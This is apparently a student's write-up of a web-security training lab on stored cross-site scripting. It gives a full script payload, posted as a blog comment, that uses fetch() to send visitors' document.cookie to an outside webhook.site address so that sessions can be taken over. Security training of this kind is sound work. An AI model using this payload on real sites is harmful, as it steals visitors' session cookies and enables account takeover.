## Lab 22 : Exploiting cross-site scripting to steal cookies

For this lab a collaborator is needed, but burp professional is needed to solve the lab.  
As I don't have, I'll only test to steal my cookie.

For this we'll use `webhook.site` , it's free for testing. We'll give our temporary domain link to a comment of a blog post. After sending we can see our lab cookie got reflected in the site `https://webhook.site/#!/view/a48eedfc-...`, whoever visits that blog ,our domain link will automatically trigger and we can get there cookie.

For doing this we'll send a payload in comment box:

```html
<script>
fetch('https://webhook.site/a48eedfc-xxxxx', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```



After giving the name,email ,click post comment.  
Then in our webhook site ,we can see our lab cookie, not the victim's .As for it we need collaborator, as burp doesn't authorize to solve lab with other domain. 




If I had collaborator , I'd have got another cookie which would be burp's bot. Then after entering that session we could have solved the lab.

